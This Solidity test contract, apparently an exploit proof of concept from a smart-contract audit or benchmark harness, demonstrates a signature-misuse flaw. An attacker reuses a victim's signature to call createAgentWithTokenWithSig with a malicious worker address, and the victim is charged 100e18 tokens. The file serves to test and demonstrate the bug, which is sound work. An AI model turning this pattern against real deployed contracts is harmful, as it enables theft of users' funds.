// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_447_L07b1_r3 is ExhibitHarness {
    address constant MALICIOUS_WORKER = address(0xBAD);

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        address attacker = address(0xA77AC);
        _attacker(attacker);
        _protocol(address(blueprint));

        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);

        bytes32 pid = keccak256("victim-project");
        string memory proposal = "base64Proposal";
        string memory serverURL = "https://server";

        (bytes memory sig, address victim) = generateSignature(pid, proposal, serverURL);
        _victim(victim);

        mockToken.mint(victim, 100e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), 100e18);

        uint256 balBefore = mockToken.balanceOf(victim);

        vm.prank(attacker);
        bytes32 requestID = blueprint.createAgentWithTokenWithSig(
            pid, proposal, MALICIOUS_WORKER, serverURL, address(mockToken), sig
        );

        uint256 balAfter = mockToken.balanceOf(victim);
        assertEq(balBefore - balAfter, 100e18, "victim did not pay");
        (, address worker) = blueprint.requestDeploymentStatus(requestID);
        assertEq(worker, MALICIOUS_WORKER, "malicious worker not assigned");
    }
}
